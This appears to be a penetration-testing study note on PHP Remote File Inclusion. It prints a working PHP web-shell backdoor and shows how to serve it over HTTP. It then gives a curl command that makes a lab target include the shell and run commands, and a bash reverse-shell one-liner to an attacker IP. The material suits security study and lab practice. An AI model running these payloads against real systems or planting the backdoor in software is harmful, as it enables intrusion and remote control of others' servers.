## 9.2.3 Remote File Inclusion (RFI)

### 🌐 What is RFI?

- **Remote File Inclusion (RFI)** allows the attacker to include **external files** (over HTTP/SMB) into a web application's execution.
    
- Unlike LFI, RFI includes **remote** files.
    
- Requires the vulnerable server to have `allow_url_include = On` (disabled by default in modern PHP).
    

---

### 🔍 How RFI Works

- Common when the app loads external resources (e.g., plugins, remote content).
    
- Discovered using similar techniques as **Directory Traversal** and **LFI**.
    

---

### 🧰 Web Shells for RFI

- Kali Linux includes web shells:
    

```
/usr/share/webshells/php/simple-backdoor.php
```

#### 🔓 Example Webshell Code:

```
<?php
if(isset($_REQUEST['cmd'])){
    echo "<pre>";
    $cmd = ($_REQUEST['cmd']);
    system($cmd);
    echo "</pre>";
    die;
}
?>
```

**Usage:**

```
http://target.com/simple-backdoor.php?cmd=cat+/etc/passwd
```

---

### 📡 Hosting the Webshell

1. Navigate to the webshell directory:
    

```
cd /usr/share/webshells/php/
```

2. Start a Python HTTP server:
    

```
python3 -m http.server 80
```

- Now the file is served from: `http://<Kali_IP>/simple-backdoor.php`
    

---

### 💥 Exploiting the RFI Vulnerability

Use `curl` to include and execute commands through the backdoor:

```
curl "http://mountaindesserts.com/meteor/index.php?page=http://192.168.119.3/simple-backdoor.php&cmd=ls"
```

#### ✅ Output:

```
<pre>
admin.php
bavarian.php
css
fonts
img
index.php
js
</pre>
```

---

### 🧨 RFI to Reverse Shell

- Like LFI, this RFI access can be used to spawn a **reverse shell** using `Netcat`.
    
- Just update the `cmd` parameter to include your payload:
    

```
bash -c "bash -i >& /dev/tcp/192.168.119.3/4444 0>&1"
```

- URL encode it and send it via the `cmd` parameter in the webshell.
    

---

### ⚠️ Notes

- RFI is less common due to hardening of PHP (`allow_url_include` is off by default).
    
- Still useful in older or misconfigured systems.
    
- Great for dropping shells, running commands, or pivoting.
